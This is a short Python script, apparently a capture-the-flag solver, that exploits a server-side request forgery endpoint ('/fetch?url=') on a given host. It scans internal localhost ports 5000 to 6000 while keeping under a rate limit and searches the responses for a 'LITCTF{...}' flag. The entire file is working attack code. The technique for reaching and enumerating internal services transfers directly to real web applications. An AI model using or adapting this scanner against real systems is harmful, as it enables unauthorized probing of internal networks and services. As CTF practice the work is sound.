import requests
import time
import re
from urllib.parse import quote

BASE = "http://136.115.87.65:31770/fetch?url="
DELAY = 0.06  # around 16 req/s, below 25 req/s

def fetch_internal(port, path="/"):
    internal = f"http://127.0.0.1:{port}{path}"
    url = BASE + quote(internal, safe="")
    try:
        r = requests.get(url, timeout=4)
        return r.status_code, r.text
    except requests.RequestException as e:
        return None, str(e)

# baseline: this is the normal app homepage
base_status, base_body = fetch_internal(5000)

print("[*] Baseline port 5000:")
print("status =", base_status, "len =", len(base_body))
print()

for port in range(5000, 6001):
    status, body = fetch_internal(port)

    # direct flag check
    m = re.search(r"LITCTF\{[^}]+\}", body)
    if m:
        print("[+] FLAG FOUND")
        print("port =", port)
        print(m.group(0))
        break

    # print anything different from normal homepage / common failed fetch
    interesting = False

    if status != base_status:
        interesting = True

    if len(body) != len(base_body):
        interesting = True

    if body != base_body and "Connection refused" not in body and "Failed" not in body:
        interesting = True

    if interesting:
        print(f"\n[+] Interesting port {port}")
        print("status =", status, "len =", len(body))
        print(body[:800])

    time.sleep(DELAY)